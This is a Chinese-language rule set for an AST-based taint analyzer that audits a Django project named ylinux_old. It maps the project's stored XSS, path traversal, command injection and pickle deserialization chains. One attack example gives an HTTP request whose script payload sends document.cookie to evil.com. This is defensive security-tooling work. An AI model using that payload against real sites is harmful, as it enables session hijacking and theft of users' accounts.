# ylinux_old 污点分析规则集 v3.0（纯 AST 结构匹配）

> **所有规则均基于 Python AST 节点结构匹配，零字符串/正则操作**  
> 引擎: [taint_analyzer.py](src/sec_agent/taint_analyzer.py) · 配套 JSON: [taint_rules_ylinux.json](taint_rules_ylinux.json)

---

## 为什么用 AST 而非正则

| 维度 | 正则匹配 | AST 结构匹配 |
|------|---------|-------------|
| `my_request.POST.get()` | ❌ 误匹配（包含子串） | ✅ 不匹配（Name.id ≠ 'request'） |
| 注释中的 `os.system` | ❌ 误匹配 | ✅ 不匹配（AST 不含注释） |
| `cursor.execute(sql)` vs `(sql, [params])` | ❌ 无法区分 | ✅ `len(node.args)` 判断参数化 |
| `eval` vs `execute` | ❌ 子串误匹配 | ✅ `node.func.id == 'eval'` 精确匹配 |
| 速度 (105文件/392KB) | 23 ms | 251 ms (10x) |
| 准确性 | 有误报/漏报 | 零结构性误报 |

### AST 匹配原理

以 `request.POST.get("body")` 为例，Python `ast.parse()` 产出：

```
Call(                                    ← isinstance(node, ast.Call)
  func=Attribute(                        ← isinstance(func, ast.Attribute)
    attr='get',                          ← func.attr == 'get'
    value=Attribute(                     ← isinstance(func.value, ast.Attribute)
      attr='POST',                       ← func.value.attr == 'POST'
      value=Name(id='request')           ← func.value.value.id == 'request'
    )
  ),
  args=[Constant(value='body')]
)
```

匹配函数 `_match_attr_chain(node, 'request', 'POST', 'get')` 从外到内逐层检查节点类型和属性值，全程不产生任何字符串。**变量名叫 `my_request`、注释里写了 `request.POST.get`、字符串字面量包含这些文本——都不会被匹配到。**

---

## 一、Source 规则（10 个 AST matcher）

每个 matcher 接收一个 AST 节点，返回 match info 或 None。

### SP-001~003: request.POST/GET/REQUEST.get() ⭐

| 字段 | 值 |
|------|-----|
| **AST 匹配方式** | `_match_attr_chain(node, 'request', 'POST', 'get')` |
| **匹配的 AST 结构** | `Call(func=Attribute(attr='get', value=Attribute(attr='POST', value=Name(id='request'))))` |
| **Taint 级别** | HIGH |
| **解释** | 直接从 HTTP POST 参数取值，绕过 Form 验证。返回值完全由客户端控制。无论参数名是什么都是 source。 |
| **不会误匹配** | `my_request.POST.get()`（Name.id ≠ 'request'）、注释/字符串中的文本 |

**项目实例：**

| 文件 | 行号 | 参数 | 安全影响 |
|------|------|------|---------|
| app/wiki/views.py | 432 | body | replayAJAX → markup='none' → 存储型 XSS |
| app/wiki/views.py | 456 | body | editPostAJAX → 同上 |
| app/account/views.py | 233 | username | ajax_login → 暴力破解 |
| app/account/views.py | 234 | password | ajax_login → 暴力破解 |

**攻击案例：**
```http
POST /wiki/topic/1/replayAJAX/
body=<script>document.location='https://evil.com/?c='+document.cookie</script>
```

**关联规则：** → PP-001 (markup='none' 传播链) → SK-003 (|safe 渲染)

---

### SP-004~006: request.POST[...]/GET[...]/REQUEST[...]

| 字段 | 值 |
|------|-----|
| **AST 匹配方式** | `_match_subscript(node, 'request', 'POST')` |
| **匹配的 AST 结构** | `Subscript(value=Attribute(attr='POST', value=Name(id='request')))` |
| **Taint 级别** | HIGH |
| **解释** | 下标访问与 .get() 安全等价。ylinux_old 中未发现直接使用下标的实例，规则保留以覆盖变更。 |

---

### SP-007: request.META.get()

| 字段 | 值 |
|------|-----|
| **AST 匹配方式** | `_match_attr_chain(node, 'request', 'META', 'get')` |
| **Taint 级别** | MEDIUM |
| **解释** | HTTP 头由客户端控制。Referer→开放重定向，X-Forwarded-For→IP伪造。 |

**项目实例：** admin/views.py:65,134,192,257,354 (Referer), ydata/util.py:169 (X-Forwarded-For)

---

### SP-008: request.COOKIES.get()

| 字段 | 值 |
|------|-----|
| **AST 匹配方式** | `_match_attr_chain(node, 'request', 'COOKIES', 'get')` |
| **Taint 级别** | MEDIUM |

---

### SP-009: request.FILES

| 字段 | 值 |
|------|-----|
| **AST 匹配方式** | `isinstance(n, ast.Attribute) and n.attr == 'FILES' and isinstance(n.value, ast.Name) and n.value.id == 'request'` |
| **Taint 级别** | HIGH |
| **解释** | 上传文件名和内容均由客户端控制。文件名未 basename 可导致路径遍历。 |

**项目实例：** ydata/views.py:40 (上传入口), :78 (f.name 拼接路径→路径遍历), ylab/views.py:31 (无鉴权上传)

---

### SP-010: request.body / request.raw_post_data

| 字段 | 值 |
|------|-----|
| **AST 匹配方式** | `isinstance(n, ast.Attribute) and n.attr in ('body', 'raw_post_data') and n.value.id == 'request'` |
| **Taint 级别** | HIGH |

---

## 二、Sink 规则（14 个 AST matcher）

### SK-001: os.system / os.popen ⭐

| 字段 | 值 |
|------|-----|
| **AST 匹配方式** | `_match_attr_chain(n, 'os', 'system')` / `_match_attr_chain(n, 'os', 'popen')` |
| **严重性** | CRITICAL |
| **类别** | COMMAND_INJECTION |
| **解释** | shell 命令执行。AST 可进一步检查参数是否含 `%` 格式化（`isinstance(arg, ast.BinOp) and isinstance(arg.op, ast.Mod)`），区分安全/危险调用。 |

**项目实例：**
```python
# app/admin/views.py:362-363
user = os.popen('whoami').read().strip()     # ← SK-001: os.popen
os.system('killall -u %s' % user)            # ← SK-001: os.system + % 格式化 → HIGH confidence
```

---

### SK-002: pickle.loads / pickle.load ⭐

| 字段 | 值 |
|------|-----|
| **AST 匹配方式** | `_match_attr_chain(n, 'pickle', 'loads') or _match_attr_chain(n, 'pickle', 'load')` |
| **严重性** | CRITICAL |
| **类别** | DESERIALIZATION |
| **解释** | pickle 反序列化可执行任意代码。AST 精确匹配 `pickle.loads`，不会误匹配 `my_pickle.loads` 或 `unpickle.loads`。 |

**项目实例：** sessions/backends/base.py:98, sessions/models.py:67

---

### SK-003: eval / exec ⭐

| 字段 | 值 |
|------|-----|
| **AST 匹配方式** | `isinstance(n.func, ast.Name) and n.func.id == 'eval'`（精确名称匹配） |
| **严重性** | CRITICAL |
| **类别** | CODE_EXECUTION |
| **为什么用精确匹配** | 字符串 `"eval" in "evaluate"` 会误匹配。AST 的 `Name.id == 'eval'` 只匹配真正的 `eval()` 调用，不匹配 `evaluate()`、`executive()`、`cursor.execute()`。 |

**项目实例：** ylinux_old 中未发现 eval/exec 调用（安全）。

---

### SK-004: cursor.execute（AST 区分参数化 vs 格式化）⭐

| 字段 | 值 |
|------|-----|
| **AST 匹配方式** | `_match_attr_chain(n, 'cursor', 'execute')` + `len(node.args) >= 2` 判断参数化 |
| **严重性** | HIGH (格式化) / LOW (参数化) |
| **类别** | SQL_INJECTION |
| **AST 的独特优势** | 正则无法区分 `cursor.execute(sql)` 和 `cursor.execute(sql, [params])`。AST 通过 `len(node.args)` 直接判断：2+ 参数 = 参数化查询（安全），1 参数 + BinOp(Mod) = 字符串格式化（危险）。 |

**项目实例：** account/backends.py:57 使用参数化查询 → **正确跳过，不误报**。

---

### SK-005~014 速查

| ID | AST 匹配方式 | 严重性 | 类别 | 说明 |
|----|-------------|--------|------|------|
| SK-005 | `_match_attr_chain(n, 'subprocess', 'Popen')` | HIGH | CMD_INJ | subprocess.Popen |
| SK-006 | `_match_attr_chain(n, 'subprocess', 'call')` | MEDIUM | CMD_INJ | subprocess.call |
| SK-007 | `_match_attr_chain(n, 'yaml', 'load')` | HIGH | DESERIAL | yaml.load (非 safe_load) |
| SK-008 | `_match_attr_chain(n, 'marshal', 'loads')` | HIGH | DESERIAL | marshal.loads |
| SK-009 | `n.func.id == '__import__'` | LOW | CODE_EXEC | 动态导入 |
| SK-010 | `n.func.id == 'mark_safe'` | HIGH | XSS | Django mark_safe |
| SK-011 | `n.func.id == 'HttpResponseRedirect'` | MEDIUM | REDIRECT | 开放重定向 |
| SK-012 | `n.func.id in ('HttpResponse', 'HttpResponseForbidden')` | MEDIUM | XSS | 反射型 XSS |
| SK-013 | `n.func.attr == 'raw'` | MEDIUM | INJECTION | Django .raw() queryset |
| SK-014 | `_match_attr_chain(n, 'subprocess', 'check_output')` | HIGH | CMD_INJ | subprocess.check_output |

---

## 三、Propagation 规则（AST 原生支持）

传播追踪不需要单独的 matcher——它由 `TaintTracker.visit_Assign()` 中的 AST 节点类型判断实现：

| ID | 传播模式 | AST 判断方式 | 说明 |
|----|---------|-------------|------|
| PP-001 | 赋值传播 `x = tainted` | `isinstance(node.value, ast.Name) and node.value.id in self.tainted` | 最基本传播 |
| PP-002 | `%` 格式化传播 | `isinstance(node.value, ast.BinOp) and isinstance(node.value.op, ast.Mod)` | `"..%s.." % tainted` |
| PP-003 | `+` 拼接传播 | `isinstance(node.value, ast.BinOp) and isinstance(node.value.op, ast.Add)` | `"prefix" + tainted` |
| PP-004 | Source 直接赋值 | `_is_source(node.value)` returns info | `x = request.POST.get(...)` |
| PP-005 | 递归表达式搜索 | `_collect_all_tainted_in_expr()` 递归遍历 BinOp/Call/Tuple/List | 深层嵌套也能找到 |

**关键设计：** 所有传播判断都是 `isinstance` + 属性比较，零字符串操作。

---

## 四、Sanitizer 规则（AST 可识别的安全模式）

| ID | Sanitizer | AST 判断方式 | 有效性 | ⚠️ 失效条件 |
|----|-----------|-------------|--------|-------------|
| SA-001 | 参数化 SQL | `len(node.args) >= 2` on cursor.execute | HIGH | 无 |
| SA-002 | Markdown safe_mode | 需 LLM/人工（AST 看不到关键字参数语义） | HIGH | markup='none' 跳过 |
| SA-003 | os.path.basename() | `_match_attr_chain(n, 'os', 'path', 'basename')` | HIGH | HTTP 上传未使用 |
| SA-004 | @login_required | AST decorator 检查 | HIGH | 不防已登录用户 |
| SA-005 | 所有权校验 | 需 LLM/人工（语义级判断） | HIGH | editPostAJAX 缺失 |
| SA-006 | Form.is_valid() | `_match_attr_chain(n, 'form', 'is_valid')` | MEDIUM | 只验格式不防注入 |
| SA-007 | int() 类型转换 | `isinstance(n.func, ast.Name) and n.func.id == 'int'` | HIGH | 需处理 ValueError |

> **注意：** Sanitizer 的 AST 识别能力有限。`safe_mode='escape'` 是关键字参数的**语义**，AST 能看到 `keyword(arg='safe_mode', value=Constant('escape'))`，但判断"这个参数是否真的起到了净化作用"需要框架知识。这部分仍依赖 LLM。

---

## 五、完整攻击链图

### Chain A: 存储型 XSS（CRITICAL）
```
SP-001 ──→ PP-004 ──→ PP-001(markup='none') ──→ SK-003(|safe)
POST body   source assign   no safe_mode          template render
                                                    ↓
                                            Victim Browser XSS
AST 证据: wiki/views.py:432 Call(func=Attribute(attr='get', ...Name('request')))
```

### Chain B: 路径遍历（CRITICAL）
```
SP-009 ──→ PP-003(+ concat) ──→ open(wb+)
FILES       f.name unsanitized    arbitrary write
AST 证据: ydata/views.py:78 BinOp(op=Add, left=Str, right=Attribute(attr='name'))
```

### Chain C: 命令注入（HIGH）
```
SK-001(os.popen) ──→ PP-002(% format) ──→ SK-001(os.system)
whoami result       "...%s" % user        shell execution
AST 证据: admin/views.py:363 Call(func=Attribute(attr='system'), args=[BinOp(op=Mod)])
         ↑ has_formatting=True → confidence=HIGH
```

### Chain D: Pickle RCE（HIGH，条件性）
```
SECRET_KEY泄露 ──→ SK-002(pickle.loads)
                    deserialization RCE
AST 证据: sessions/models.py:67 Call(func=Attribute(attr='loads', value=Name('pickle')))
```

---

## 六、性能基准

| 方法 | 105 文件 / 392 KB | 吞吐量 |
|------|-------------------|--------|
| Regex (10 patterns) | 23 ms | 16.4 MB/s |
| **AST (parse + walk)** | **251 ms** | **1.5 MB/s** |
| 倍率 | 10.8x | — |

> 对于 SecAgent 场景（单次分析中小项目），251ms 完全可接受。LLM API 每轮几秒才是瓶颈。

---

*规则集 v3.0 (纯 AST) | 2026-12-29 | 引擎: taint_analyzer.py*
